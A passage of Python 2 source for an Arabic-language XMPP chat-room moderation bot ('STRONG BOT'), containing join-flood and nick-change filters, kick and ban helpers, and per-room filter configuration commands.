                  kick1(s, "ممنوع تغيير الاسماء بصورة سريعة داخل الروم \n STRONG BOT [2022]")
                  return					  
                if "off" not in FILTER_FASTJOIN:      #فلتر الدخول السريع 
                        if not chat in	FAST_JOIN:
                         FAST_JOIN[chat]={}				
                        if not chat in FILTER_USER.keys():
                                FILTER_USER[chat]={}
                        if not jid in FILTER_USER[chat].keys():
                                FILTER_USER[chat][jid]={'lfly':0, 'lastprs':0,'new':0,'timz':0,'top':0}						
                        if ni_aa != True:
                         if st_aa != True:								  
                          if time.time()-FILTER_USER[chat][jid]['lastprs']<=TIME_JOIN:						
                                if not 'JOIN' in FAST_JOIN[chat].keys():                                
                                    FILTER_USER[chat][jid]['lfly']+=1
                                    if FILTER_USER[chat][jid]['lfly']>2:     
                                         del FILTER_chang[chat][jid]
                                         filter_pres_start(m, XFiltMSG[64],type,query,iq,chat,jid,xs,cljid)
                                         return
                                elif FAST_JOIN[chat]['JOIN']=='تعطيل'.decode('utf8'):
                                        pass

                                elif FAST_JOIN[chat]['JOIN']=='فصل'.decode('utf8'):
                                        ban1(cljid, chat, XFiltMSG[64], jid)
                                        return							
                                elif FAST_JOIN[chat]['JOIN']=='حجب'.decode('utf8'):
                                    FILTER_USER[chat][jid]['lfly']+=1
                                    if FILTER_USER[chat][jid]['lfly']>NEW_JOIN:
                                         filter_pres_start(m, XFiltMSG[64],type,query,iq,chat,jid,xs,cljid)
                                         return

                                        
                                                
                          else: 
                                FILTER_USER[chat][jid]['lfly']=0
                                FILTER_USER[chat][jid]['top']=0
                                FILTER_USER[chat][jid]['lastprs']=time.time()

                        
                try: 

                                if jid in CHNICK[chat].keys():
                                        i = xs_003(m, "".join(CHNICK1[chat].keys()).split(jid+" ")[1].split("#")[0])
                                        query.addRawXml(i.toXml())
                                        reactor.callFromThread(iq.send, xs['from'],)
                                        return

                except: pass
                try:                                 
                                if jid in CHSTATUS[chat].keys():
                                        i = xs_002(m, "".join(CHSTATUS1[chat].keys()).split(jid+" ")[1].split("#")[0])
                                        query.addRawXml(i.toXml())
                                        reactor.callFromThread(iq.send, xs['from'],)
                                        return
                except: pass    						
        query.addRawXml(m.toXml())
        reactor.callFromThread(iq.send, xs['from'])
	
		
def speed_chang_status(st_aa,status,chat,jid): 
 
 if st_aa == True:
  if time.time()-FILTER_chang[chat][jid]['time']<=10:
   FILTER_chang[chat][jid]['len1']+=1 
   if FILTER_chang[chat][jid]['len1']>= 2: 
    return True
  else: 
   FILTER_chang[chat][jid]['time']= time.time()
   FILTER_chang[chat][jid]['len1']=0
   FILTER_chang[chat][jid]['status']= status    
   return False
  
def speed_chang_nick(ni_aa,nick,chat,jid):   
 if ni_aa == True: 
  if time.time()-FILTER_chang[chat][jid]['time']<=10:
   FILTER_chang[chat][jid]['len']+=1 
   if FILTER_chang[chat][jid]['len']>= 2: 
    return True
  else: 
   FILTER_chang[chat][jid]['time']= time.time()
   FILTER_chang[chat][jid]['len']=0
   FILTER_chang[chat][jid]['nick']= nick   
   return False
	
def test_chang_nick(nick,chat,jid):
 if nick != FILTER_chang[chat][jid]['nick']:
  FILTER_chang[chat][jid]['nick']=nick 
  return True
 else: 
  return False
 
def test_chang_status(status,chat,jid):	
 if status != FILTER_chang[chat][jid]['status']:
  FILTER_chang[chat][jid]['status']=status
  return True
 else: return False 

######################################################
######################################################
#اوامر التغيير

def add_chmsg(t, s, p):
        f = ''
        if not s[1] in GROUPCHATS:
                return
        if not s[1] in CHMSG:
                CHMSG[s[1]]={}
        if not s[1] in CHMSG1:
                CHMSG1[s[1]]={}				
        if not p:
                f = '\n'.join(CHMSG1[s[1]].keys())
                if t == 'groupchat':
                        reply(t, s, s[2]+' : '+XChMsg[0])							
                reply('chat', s, XChMsg[1]+(f if not f.isspace() else '..؟').replace("#",""))
        elif "@" not in p:
                reply(t, s, s[2]+' : '+XChMsg[2])
        elif " ".split("@")[0] not in p:
                reply(t, s, s[2]+' : '+XChMsg[3])                
        else:
                if not p.split(" ")[0] in CHMSG[s[1]].keys():
                        CHMSG[s[1]][p.split(" ")[0]]={}
                        reply(t, s, s[2]+' : '+XChMsg[4])
                        write_file(CHMSG_FILE, str(CHMSG))
                        CHMSG1[s[1]][p+"#"]={}	
                        write_file(CHMSG1_FILE, str(CHMSG1))						

                else:                       
                        reply(t, s, s[2]+' : '+XChMsg[5])

def remove_chmsg(t, s, p):
        f = ''
        if not s[1] in GROUPCHATS:
                return
        if not s[1] in CHMSG:
                CHMSG[s[1]]={}
        if not s[1] in CHMSG1:
                CHMSG1[s[1]]={}				
        if not p:
                f = '\n'.join(CHMSG1[s[1]].keys())
                if t == 'groupchat':
                        reply(t, s, s[2]+' : '+XChMsg[0])							             
                reply('chat', s, XChMsg[1]+(f if not f.isspace() else '..؟').replace("#",""))	
        elif "@" not in p:
                reply(t, s, s[2]+' : '+XChMsg[6])	
        elif " ".split("@")[0] not in p:
                reply(t, s, s[2]+' : '+XChMsg[7])   				
        else:
                if not p+"#" in CHMSG1[s[1]].keys():
                        reply(t, s, s[2]+' : '+XChMsg[8])
                else:
                        del CHMSG[s[1]][p.split(" ")[0]]
                        del CHMSG1[s[1]][p+"#"]						
                        reply(t, s, s[2]+' : '+XChMsg[9])
                        write_file(CHMSG_FILE, str(CHMSG))
                        write_file(CHMSG1_FILE, str(CHMSG1))						
								

						
register(add_chmsg, XFilter[49], 30)
register(remove_chmsg, XFilter[50], 30)

def add_chnick(t, s, p):
        f = ''
        if not s[1] in GROUPCHATS:
                return
        if not s[1] in CHNICK:
                CHNICK[s[1]]={}
        if not s[1] in CHNICK1:
                CHNICK1[s[1]]={}				
        if not p:
                f = '\n'.join(CHNICK1[s[1]].keys())
                if t == 'groupchat':
                        reply(t, s, s[2]+' : '+XChNick[0])							
                reply('chat', s, XChNick[1]+(f if not f.isspace() else '..؟').replace("#",""))
        elif "@" not in p:
                reply(t, s, s[2]+' : '+XChNick[2])
        elif " ".split("@")[0] not in p:
                reply(t, s, s[2]+' : '+XChNick[3])                
        else:
                if not p.split(" ")[0] in CHNICK[s[1]].keys():
                        CHNICK[s[1]][p.split(" ")[0]]={}
                        reply(t, s, s[2]+' : '+XChNick[4])
                        write_file(CHNICK_FILE, str(CHNICK))
                        CHNICK1[s[1]][p+"#"]={}	
                        write_file(CHNICK1_FILE, str(CHNICK1))						

                else:                       
                        reply(t, s, s[2]+' : '+XChNick[5])

def remove_chnick(t, s, p):
        f = ''
        if not s[1] in GROUPCHATS:
                return
        if not s[1] in CHNICK:
                CHNICK[s[1]]={}
        if not s[1] in CHNICK1:
                CHNICK1[s[1]]={}				
        if not p:
                f = '\n'.join(CHNICK1[s[1]].keys())
                if t == 'groupchat':
                        reply(t, s, s[2]+' : '+XChNick[0])							             
                reply('chat', s, XChNick[1]+(f if not f.isspace() else '..؟').replace("#",""))	
        elif "@" not in p:
                reply(t, s, s[2]+' : '+XChNick[6])	
        elif " ".split("@")[0] not in p:
                reply(t, s, s[2]+' : '+XChNick[7])   				
        else:
                if not p+"#" in CHNICK1[s[1]].keys():
                        reply(t, s, s[2]+' : '+XChNick[8])
                else:
                        del CHNICK[s[1]][p.split(" ")[0]]
                        del CHNICK1[s[1]][p+"#"]						
                        reply(t, s, s[2]+' : '+XChNick[9])
                        write_file(CHNICK_FILE, str(CHNICK))
                        write_file(CHNICK1_FILE, str(CHNICK1))						
								

						
register(add_chnick, XFilter[51], 30)
register(remove_chnick, XFilter[52], 30)
def add_CHSTATUS(t, s, p):
        f = ''
        if not s[1] in GROUPCHATS:
                return
        if not s[1] in CHSTATUS:
                CHSTATUS[s[1]]={}
        if not s[1] in CHSTATUS1:
                CHSTATUS1[s[1]]={}				
        if not p:
                f = '\n'.join(CHSTATUS1[s[1]].keys())
                if t == 'groupchat':
                        reply(t, s, s[2]+' : '+XChStatus[0])							
                reply('chat', s, XChStatus[1]+(f if not f.isspace() else '..؟').replace("#",""))
        elif "@" not in p:
                reply(t, s, s[2]+' : '+XChStatus[2])
        elif " ".split("@")[0] not in p:
                reply(t, s, s[2]+' : '+XChStatus[3])                
        else:
                if not p.split(" ")[0] in CHSTATUS[s[1]].keys():
                        CHSTATUS[s[1]][p.split(" ")[0]]={}
                        reply(t, s, s[2]+' : '+XChStatus[4])
                        write_file(CHSTATUS_FILE, str(CHSTATUS))
                        CHSTATUS1[s[1]][p+"#"]={}	
                        write_file(CHSTATUS1_FILE, str(CHSTATUS1))						

                else:                       
                        reply(t, s, s[2]+' : '+XChStatus[5])

def remove_CHSTATUS(t, s, p):
        f = ''
        if not s[1] in GROUPCHATS:
                return
        if not s[1] in CHSTATUS:
                CHSTATUS[s[1]]={}
        if not s[1] in CHSTATUS1:
                CHSTATUS1[s[1]]={}				
        if not p:
                f = '\n'.join(CHSTATUS1[s[1]].keys())
                if t == 'groupchat':
                        reply(t, s, s[2]+' : '+XChStatus[0])							             
                reply('chat', s, XChStatus[1]+(f if not f.isspace() else '..؟').replace("#",""))	
        elif "@" not in p:
                reply(t, s, s[2]+' : '+XChStatus[6])	
        elif " ".split("@")[0] not in p:
                reply(t, s, s[2]+' : '+XChStatus[7])   				
        else:
                if not p+"#" in CHSTATUS1[s[1]].keys():
                        reply(t, s, s[2]+' : '+XChStatus[8])
                else:
                        del CHSTATUS[s[1]][p.split(" ")[0]]
                        del CHSTATUS1[s[1]][p+"#"]						
                        reply(t, s, s[2]+' : '+XChStatus[9])
                        write_file(CHSTATUS_FILE, str(CHSTATUS))
                        write_file(CHSTATUS1_FILE, str(CHSTATUS1))						
								

						
register(add_CHSTATUS, XFilter[39], 30)
register(remove_CHSTATUS, XFilter[40], 30)
######################################################
######################################################
#ارتباطات فلاتر
def xs_005(m,vv1,status):
        i = domish.Element(('jabber:client', 'presence'))  	
        gg= vv1			
        vv = '%s/%s'%(m['to'].split('/',1)[0],gg)	
        i['to']= vv
        i['from']=m['from']	
        i.addElement('status', 'jabber:client', 'الروم تحت هيمنة بوت سترونج تم تغيير بياناتك بالكامل')
        i.addElement('show', 'jabber:client', 'away')
        return i 
		

def visitor2(s, reason):
    jid_nick = 'jid'
    rol_affl = 'role'
    set_to = 'visitor'
    user = s[2]
    jid = get_true_jid(s)
    packet = IQ(CLIENTS[s[3]], 'set')
    query = packet.addElement('query', 'http://jabber.org/protocol/muc#admin')
    i = query.addElement('item')
    i[jid_nick] = user
    i[rol_affl] = set_to
    i.addElement('reason').addContent(reason)
    reactor.callFromThread(packet.send, s[1])
def kick2(s, reason):
    jid_nick = 'jid'
    rol_affl = 'role'
    set_to = 'none'
    user = s[2]
    jid = get_true_jid(s)
    packet = IQ(CLIENTS[s[3]], 'set')
    query = packet.addElement('query', 'http://jabber.org/protocol/muc#admin')
    i = query.addElement('item')
    i[jid_nick] = user
    i[rol_affl] = set_to
    i.addElement('reason').addContent(reason)
    reactor.callFromThread(packet.send, s[1])		




register_iq_handler(Muc_Filter)

def pv_msg(m, msg):
        body = None
        for x in m.elements():
                if x.name == 'body':
                        try: body = x.__str__()
                        except: pass
        ms = domish.Element(('jabber:client','message'))
        ms['to'] = m['from']
        ms['from'] = m['to']
        ms['type'] = 'chat'
        ms.addElement("body", "jabber:client", msg.decode('utf8'))
        return ms			
def load_banos444():
        try:
                fp1 = file("plugins/BAN.py")
                exec fp1 in globals()
                fp1.close()
        except:
                raise		
		
	
					
def add_len(t, s, p):
 if "off" in FILTER_MaXMsG: reply(t, s, s[2]+' : '+"يرجى التحدث مع مصمم البوت حول هذا الامر")
 else: 
        if not s[1] in GROUPCHATS:
                return
        if not s[1] in MUC_FCON:
                MUC_FCON[s[1]]={}
        if p in ['تعطيل'.decode('utf8'),'فصل'.decode('utf8'),'حجب'.decode('utf8'),'طرد'.decode('utf8'),'صامت'.decode('utf8'),'تغيير'.decode('utf8')]:
                MUC_FCON[s[1]]["len"]=p
                write_file(MUC_FCONX_FILE, str(MUC_FCON))
                reply(t, s, s[2]+' : '+XFilterRE[8])
                load_banos444()
        else:
                if not p in ['تعطيل'.decode('utf8'),'فصل'.decode('utf8'),'حجب'.decode('utf8'),'طرد'.decode('utf8'),'صامت'.decode('utf8'),'تغيير'.decode('utf8')] and "len" not in ''.join(MUC_FCON[s[1]].keys()):	
                        reply(t, s, s[2]+' : '+XFilterRE[4]%(FILTER_MaXMsG))	
                else:
                        f = ''.join(MUC_FCON[s[1]]["len"])		
                        reply(t, s, s[2]+' : '+XFilterRE[4]%(f if not f.isspace() else '..؟'))
def add_cens(t, s, p):
 if "off" in FILTER_CENSOR: reply(t, s, s[2]+' : '+"يرجى التحدث مع مصمم البوت حول هذا الامر")
 else: 
        if not s[1] in GROUPCHATS:
                return
        if not s[1] in MUC_MSG:
                MUC_MSG[s[1]]={}
        if p in ['تعطيل'.decode('utf8'),'فصل'.decode('utf8'),'حجب'.decode('utf8'),'طرد'.decode('utf8'),'صامت'.decode('utf8'),'تغيير'.decode('utf8')]:
                MUC_MSG[s[1]]["cans"]=p
                write_file(MUC_MSG_FILE, str(MUC_MSG))
                reply(t, s, s[2]+' : '+XFilterRE[8])
                load_banos444()
        else:
                if not p in ['تعطيل'.decode('utf8'),'فصل'.decode('utf8'),'حجب'.decode('utf8'),'طرد'.decode('utf8'),'صامت'.decode('utf8'),'تغيير'.decode('utf8')] and "cans" not in ''.join(MUC_MSG[s[1]].keys()):	
                        reply(t, s, s[2]+' : '+XFilterRE[4]%(FILTER_CENSOR))	
                else:
                        f = ''.join(MUC_MSG[s[1]]["cans"])		
                        reply(t, s, s[2]+' : '+XFilterRE[4]%(f if not f.isspace() else '..؟'))		
def add_adb(t, s, p):
 if "off" in FILTER_ADB: reply(t, s, s[2]+' : '+"يرجى التحدث مع مصمم البوت حول هذا الامر")
 else: 
        if not s[1] in GROUPCHATS:
                return
        if not s[1] in MUC_adb:
                MUC_adb[s[1]]={}
        if p in ['تعطيل'.decode('utf8'),'فصل'.decode('utf8'),'حجب'.decode('utf8'),'طرد'.decode('utf8'),'صامت'.decode('utf8'),'تغيير'.decode('utf8')]:
                MUC_adb[s[1]]["adblock"]=p
                write_file(MUC_adb_FILE, str(MUC_adb))
                reply(t, s, s[2]+' : '+XFilterRE[8])
                load_banos444()
        else:
                if not p in ['تعطيل'.decode('utf8'),'فصل'.decode('utf8'),'حجب'.decode('utf8'),'طرد'.decode('utf8'),'صامت'.decode('utf8'),'تغيير'.decode('utf8')] and "adblock" not in ''.join(MUC_adb[s[1]].keys()):	
                        reply(t, s, s[2]+' : '+XFilterRE[4]%(FILTER_ADB))	
                else:
                        f = ''.join(MUC_adb[s[1]]["adblock"])		
                        reply(t, s, s[2]+' : '+XFilterRE[4]%(f if not f.isspace() else '..؟'))	
def add_answer(t, s, p):
 if "off" in FILTER_ANswer: reply(t, s, s[2]+' : '+"يرجى التحدث مع مصمم البوت حول هذا الامر")
 else: 
        if not s[1] in GROUPCHATS:
                return
        if not s[1] in MUC_answer:
                MUC_answer[s[1]]={}
        if p in ['تعطيل'.decode('utf8'),'فصل'.decode('utf8'),'حجب'.decode('utf8'),'طرد'.decode('utf8'),'صامت'.decode('utf8'),'تغيير'.decode('utf8')]:
                MUC_answer[s[1]]["answer"]=p
                write_file(MUC_answer_FILE, str(MUC_answer))
                reply(t, s, s[2]+' : '+XFilterRE[8])
                load_banos444()
        else:
                if not p in ['تعطيل'.decode('utf8'),'فصل'.decode('utf8'),'حجب'.decode('utf8'),'طرد'.decode('utf8'),'صامت'.decode('utf8'),'تغيير'.decode('utf8')] and "answer" not in ''.join(MUC_answer[s[1]].keys()):
                        reply(t, s, s[2]+' : '+XFilterRE[4]%(FILTER_ANswer))		
                else:
                        f = ''.join(MUC_answer[s[1]]["answer"])		
                        reply(t, s, s[2]+' : '+XFilterRE[4]%(f if not f.isspace() else '..؟'))	

def add_rep(t, s, p):
 if "off" in FILTER_MSG_REP: reply(t, s, s[2]+' : '+"يرجى التحدث مع مصمم البوت حول هذا الامر")
 else:
        if not s[1] in GROUPCHATS:
                return
        if not s[1] in MUC_rep:
                MUC_rep[s[1]]={}
        if p in ['تعطيل'.decode('utf8'),'فصل'.decode('utf8'),'حجب'.decode('utf8'),'طرد'.decode('utf8'),'صامت'.decode('utf8')]:
                MUC_rep[s[1]]["rep"]=p
                write_file(MUC_rep_FILE, str(MUC_rep))
                reply(t, s, s[2]+' : '+XFilterRE[8])
                load_banos444()
        else:
                if not p in ['تعطيل'.decode('utf8'),'فصل'.decode('utf8'),'حجب'.decode('utf8'),'طرد'.decode('utf8'),'صامت'.decode('utf8')] and "rep" not in ''.join(MUC_rep[s[1]].keys()):	
                        reply(t, s, s[2]+' : '+XFilterRE[5]%(FILTER_MSG_REP))	
                else:
                        f = ''.join(MUC_rep[s[1]]["rep"])		
                        reply(t, s, s[2]+' : '+XFilterRE[5]%(f if not f.isspace() else '..؟'))
def add_speed(t, s, p):
 if "off" in FILTER_MSG_SPEED: reply(t, s, s[2]+' : '+"يرجى التحدث مع مصمم البوت حول هذا الامر")
 else:
        if not s[1] in GROUPCHATS:
                return
        if not s[1] in MUC_speed:
                MUC_speed[s[1]]={}
        if p in ['تعطيل'.decode('utf8'),'فصل'.decode('utf8'),'حجب'.decode('utf8'),'طرد'.decode('utf8'),'صامت'.decode('utf8')]:
                MUC_speed[s[1]]["speed"]=p
                write_file(MUC_speed_FILE, str(MUC_speed))
                reply(t, s, s[2]+' : '+XFilterRE[8])
                load_banos444()
        else:
                if not p in ['تعطيل'.decode('utf8'),'فصل'.decode('utf8'),'حجب'.decode('utf8'),'طرد'.decode('utf8'),'صامت'.decode('utf8')] and "speed" not in ''.join(MUC_speed[s[1]].keys()):	
                        reply(t, s, s[2]+' : '+XFilterRE[5]%(FILTER_MSG_SPEED))	
                else:
                        f = ''.join(MUC_speed[s[1]]["speed"])		
                        reply(t, s, s[2]+' : '+XFilterRE[5]%(f if not f.isspace() else '..؟'))		
def add_nickx(t, s, p):
 if "off" in FILTER_MAXNICK: reply(t, s, s[2]+' : '+"يرجى التحدث مع مصمم البوت حول هذا الامر")
 else:
        if not s[1] in GROUPCHATS:
                return
        if not s[1] in MUC_nick:
                MUC_nick[s[1]]={}
        if p in ['تعطيل'.decode('utf8'),'فصل'.decode('utf8'),'حجب'.decode('utf8'),'تغيير'.decode('utf8')]:
                MUC_nick[s[1]]["nick"]=p
                write_file(MUC_nick_FILE, str(MUC_nick))
                reply(t, s, s[2]+' : '+XFilterRE[8])
                load_banos444()
        else:
                if not p in ['تعطيل'.decode('utf8'),'فصل'.decode('utf8'),'حجب'.decode('utf8'),'تغيير'.decode('utf8')] and "nick" not in ''.join(MUC_nick[s[1]].keys()):	
                        reply(t, s, s[2]+' : '+XFilterRE[6]%(FILTER_MAXNICK))	
                if not p in ['تعطيل'.decode('utf8'),'فصل'.decode('utf8'),'حجب'.decode('utf8'),'تغيير'.decode('utf8')]:
                        f = ''.join(MUC_nick[s[1]]["nick"])		
                        reply(t, s, s[2]+' : '+XFilterRE[6]%(f if not f.isspace() else '..؟'))		
def add_statusx(t, s, p):
 if "off" in FILTER_MAX_Status: reply(t, s, s[2]+' : '+"يرجى التحدث مع مصمم البوت حول هذا الامر")
 else:
        if not s[1] in GROUPCHATS:
                return
        if not s[1] in MUC_status:
                MUC_status[s[1]]={}
        if p in ['تعطيل'.decode('utf8'),'فصل'.decode('utf8'),'حجب'.decode('utf8'),'تغيير'.decode('utf8')]:
                MUC_status[s[1]]["status"]=p
                write_file(MUC_status_FILE, str(MUC_status))
                reply(t, s, s[2]+' : '+XFilterRE[8])
                load_banos444()
        else:
                if not p in ['تعطيل'.decode('utf8'),'فصل'.decode('utf8'),'حجب'.decode('utf8'),'تغيير'.decode('utf8')] and "status" not in ''.join(MUC_status[s[1]].keys()):	
                        reply(t, s, s[2]+' : '+XFilterRE[6]%(FILTER_MAX_Status))	
                else:
                        f = ''.join(MUC_status[s[1]]["status"])		
                        reply(t, s, s[2]+' : '+XFilterRE[6]%(f if not f.isspace() else '..؟'))	
def add_statusr(t, s, p):
 if "off" in FILTER_Status_MSG: reply(t, s, s[2]+' : '+"يرجى التحدث مع مصمم البوت حول هذا الامر")
 else:
        if not s[1] in GROUPCHATS:
                return
        if not s[1] in MUC_statusr:
                MUC_statusr[s[1]]={}
        if p in ['تعطيل'.decode('utf8'),'فصل'.decode('utf8'),'حجب'.decode('utf8'),'تغيير'.decode('utf8')]:
                MUC_statusr[s[1]]["statusr"]=p
                write_file(MUC_statusr_FILE, str(MUC_statusr))
                reply(t, s, s[2]+' : '+XFilterRE[8])
                load_banos444()
        else:
                if not p in ['تعطيل'.decode('utf8'),'فصل'.decode('utf8'),'حجب'.decode('utf8'),'تغيير'.decode('utf8')] and "statusr" not in ''.join(MUC_statusr[s[1]].keys()):	
                        reply(t, s, s[2]+' : '+XFilterRE[6]%(FILTER_Status_MSG))
                else:
                        f = ''.join(MUC_statusr[s[1]]["statusr"])		
                        reply(t, s, s[2]+' : '+XFilterRE[6]%(f if not f.isspace() else '..؟'))	
def add_statusz(t, s, p):
 if "off" in FILTER_Status_AbD: reply(t, s, s[2]+' : '+"يرجى التحدث مع مصمم البوت حول هذا الامر")
 else:
        if not s[1] in GROUPCHATS:
                return
        if not s[1] in MUC_statusz:
                MUC_statusz[s[1]]={}
        if p in ['تعطيل'.decode('utf8'),'فصل'.decode('utf8'),'حجب'.decode('utf8'),'تغيير'.decode('utf8')]:
                MUC_statusz[s[1]]["statusz"]=p
                write_file(MUC_statusz_FILE, str(MUC_statusz))
                reply(t, s, s[2]+' : '+XFilterRE[8])
                load_banos444()
        else:
                if not p in ['تعطيل'.decode('utf8'),'فصل'.decode('utf8'),'حجب'.decode('utf8'),'تغيير'.decode('utf8')] and "statusz" not in ''.join(MUC_statusz[s[1]].keys()):	
                        reply(t, s, s[2]+' : '+XFilterRE[6]%(FILTER_Status_AbD))	
                else:
                        f = ''.join(MUC_statusz[s[1]]["statusz"])		
                        reply(t, s, s[2]+' : '+XFilterRE[6]%(f if not f.isspace() else '..؟'))				
			
def add_resx(t, s, p):
 if "off" in FILTER_MAXRES: reply(t, s, s[2]+' : '+"يرجى التحدث مع مصمم البوت حول هذا الامر")
 else:
        if not s[1] in GROUPCHATS:
                return
        if not s[1] in MUC_res:
                MUC_res[s[1]]={}
        if p in ['تعطيل'.decode('utf8'),'فصل'.decode('utf8'),'حجب'.decode('utf8')]:
                MUC_res[s[1]]["res"]=p
                write_file(MUC_res_FILE, str(MUC_res))
                reply(t, s, s[2]+' : '+XFilterRE[8])
                load_banos444()
        else:
                if not p in ['تعطيل'.decode('utf8'),'فصل'.decode('utf8'),'حجب'.decode('utf8')] and "res" not in ''.join(MUC_res[s[1]].keys()):	
                        reply(t, s, s[2]+' : '+XFilterRE[7]%(FILTER_MAXRES))	
                else:
                        f = ''.join(MUC_res[s[1]]["res"])		
                        reply(t, s, s[2]+' : '+XFilterRE[7]%(f if not f.isspace() else '..؟'))				
						
def add_nickz(t, s, p):
 if "off" in FILTER_NICK_None: reply(t, s, s[2]+' : '+"يرجى التحدث مع مصمم البوت حول هذا الامر")
 else:
        if not s[1] in GROUPCHATS:
                return
        if not s[1] in MUC_nickz:
                MUC_nickz[s[1]]={}
        if p in ['تعطيل'.decode('utf8'),'فصل'.decode('utf8'),'حجب'.decode('utf8'),'تغيير'.decode('utf8')]:
                MUC_nickz[s[1]]["nickz"]=p
                write_file(MUC_nickz_FILE, str(MUC_nickz))
                reply(t, s, s[2]+' : '+XFilterRE[8])
                load_banos444()
        else:
                if not p in ['تعطيل'.decode('utf8'),'فصل'.decode('utf8'),'حجب'.decode('utf8'),'تغيير'.decode('utf8')] and "nickz" not in ''.join(MUC_nickz[s[1]].keys()):	
                        reply(t, s, s[2]+' : '+XFilterRE[6]%(FILTER_NICK_None))		
                else:
                        f = ''.join(MUC_nickz[s[1]]["nickz"])		
                        reply(t, s, s[2]+' : '+XFilterRE[6]%(f if not f.isspace() else '..؟'))	
def add_nickr(t, s, p):
 if "off" in FILTER_NICK: reply(t, s, s[2]+' : '+"يرجى التحدث مع مصمم البوت حول هذا الامر")
 else:
        if not s[1] in GROUPCHATS:
                return
        if not s[1] in MUC_nickr:
                MUC_nickr[s[1]]={}
        if p in ['تعطيل'.decode('utf8'),'فصل'.decode('utf8'),'حجب'.decode('utf8'),'تغيير'.decode('utf8')]:
                MUC_nickr[s[1]]["nickr"]=p
                write_file(MUC_nickr_FILE, str(MUC_nickr))
                reply(t, s, s[2]+' : '+XFilterRE[8])
                load_banos444()
        else:
                if not p in ['تعطيل'.decode('utf8'),'فصل'.decode('utf8'),'حجب'.decode('utf8'),'تغيير'.decode('utf8')] and "nickr" not in ''.join(MUC_nickr[s[1]].keys()):	
                        reply(t, s, s[2]+' : '+XFilterRE[6]%(FILTER_NICK))	
                else:
                        f = ''.join(MUC_nickr[s[1]]["nickr"])		
                        reply(t, s, s[2]+' : '+XFilterRE[6]%(f if not f.isspace() else '..؟'))			
def FAST_JOIN(t, s, p):
 if "off" in FILTER_FASTJOIN: reply(t, s, s[2]+' : '+"يرجى التحدث مع مصمم البوت حول هذا الامر")
 else:
        if not s[1] in GROUPCHATS:
                return
        if not s[1] in FAST_JOIN:
                FAST_JOIN[s[1]]={}
        if p in ['تعطيل'.decode('utf8'),'فصل'.decode('utf8'),'حجب'.decode('utf8')]:
                FAST_JOIN[s[1]]["JOIN"]=p
                write_file(FAST_JOIN_FILE, str(FAST_JOIN))
                reply(t, s, s[2]+' : '+XFilterRE[8])
                load_banos444()		
        else:
                if not p in ['تعطيل'.decode('utf8'),'فصل'.decode('utf8'),'حجب'.decode('utf8')] and "JOIN" not in ''.join(FAST_JOIN[s[1]].keys()):	
                        reply(t, s, s[2]+' : '+XFilterRE[7]%(FILTER_FASTJOIN))
                else:
                        f = ''.join(FAST_JOIN[s[1]]["JOIN"])		
                        reply(t, s, s[2]+' : '+XFilterRE[7]%(f if not f.isspace() else '..؟'))

def MSG_NONE4(t, s, p):
 if "off" in FILTER_MSG_NONE: reply(t, s, s[2]+' : '+"يرجى التحدث مع مصمم البوت حول هذا الامر")
 else:
        if not s[1] in GROUPCHATS:
                return
        if not s[1] in NONE_MSGXX:
                NONE_MSGXX[s[1]]={}
        if p in ['تعطيل'.decode('utf8'),'فصل'.decode('utf8'),'حجب'.decode('utf8'),'طرد'.decode('utf8'),'صامت'.decode('utf8'),'تغيير'.decode('utf8')]:
                NONE_MSGXX[s[1]]["none"]=p
                write_file(NONE_MSGXX_FILE, str(NONE_MSGXX))
                reply(t, s, s[2]+' : '+XFilterRE[8])
                load_banos444()
        else:
                if not p in ['تعطيل'.decode('utf8'),'فصل'.decode('utf8'),'حجب'.decode('utf8'),'طرد'.decode('utf8'),'صامت'.decode('utf8'),'تغيير'.decode('utf8')] and "none" not in ''.join(NONE_MSGXX[s[1]].keys()):	
                        reply(t, s, s[2]+' : '+XFilterRE[4]%(FILTER_MSG_NONE))
                else:
                        f = ''.join(NONE_MSGXX[s[1]]["none"])		
                        reply(t, s, s[2]+' : '+XFilterRE[4]%(f if not f.isspace() else '..؟'))	
def MSG_SPACE4(t, s, p):
 if "off" in FILTER_SPACE: reply(t, s, s[2]+' : '+"يرجى التحدث مع مصمم البوت حول هذا الامر")
 else:
        if not s[1] in GROUPCHATS:
                return
        if not s[1] in SPACE_MSGX:
                SPACE_MSGX[s[1]]={}
        if p in ['تعطيل'.decode('utf8'),'فصل'.decode('utf8'),'حجب'.decode('utf8'),'طرد'.decode('utf8'),'صامت'.decode('utf8'),'تغيير'.decode('utf8')]:
                SPACE_MSGX[s[1]]["space"]=p
                write_file(SPACE_MSGX_FILE, str(SPACE_MSGX))
                reply(t, s, s[2]+' : '+XFilterRE[8])
                load_banos444()
        else:
                if not p in ['تعطيل'.decode('utf8'),'فصل'.decode('utf8'),'حجب'.decode('utf8'),'طرد'.decode('utf8'),'صامت'.decode('utf8'),'تغيير'.decode('utf8')] and "space" not in ''.join(SPACE_MSGX[s[1]].keys()):	
                        reply(t, s, s[2]+' : '+XFilterRE[4]%(FILTER_SPACE))	
                else:
                        f = ''.join(SPACE_MSGX[s[1]]["space"])		
                        reply(t, s, s[2]+' : '+XFilterRE[4]%(f if not f.isspace() else '..؟'))	
def MUC_SPAM2e(t, s, p):

 if "off" in FILTER_SPAM2: reply(t, s, s[2]+' : '+"يرجى التحدث مع مصمم البوت حول هذا الامر")
 else:
        if not s[1] in GROUPCHATS:
                return
        if not s[1] in MUC_SPAM2:
                MUC_SPAM2[s[1]]={}
        if p in ['تعطيل'.decode('utf8'),'فصل'.decode('utf8'),'حجب'.decode('utf8'),'طرد'.decode('utf8'),'صامت'.decode('utf8'),'تغيير'.decode('utf8')]:
                MUC_SPAM2[s[1]]["spam2"]=p
                write_file(MUC_SPAM2_FILE, str(MUC_SPAM2))
                reply(t, s, s[2]+' : '+XFilterRE[8])
                load_banos444()
        else:
                if not p in ['تعطيل'.decode('utf8'),'فصل'.decode('utf8'),'حجب'.decode('utf8'),'طرد'.decode('utf8'),'صامت'.decode('utf8'),'تغيير'.decode('utf8')] and "spam2" not in ''.join(MUC_SPAM2[s[1]].keys()):	
                        reply(t, s, s[2]+' : '+XFilterRE[4]%(FILTER_SPAM2))	
                else:
                        f = ''.join(MUC_SPAM2[s[1]]["spam2"])		
                        reply(t, s, s[2]+' : '+XFilterRE[4]%(f if not f.isspace() else '..؟'))							

def add_flood(t, s, p):
 if "off" in FILTER_FLOOD: reply(t, s, s[2]+' : '+"يرجى التحدث مع مصمم البوت حول هذا الامر")
 else:
        if not s[1] in GROUPCHATS:
                return
        if not s[1] in MUC_FCON8:
                MUC_FCON8[s[1]]={}
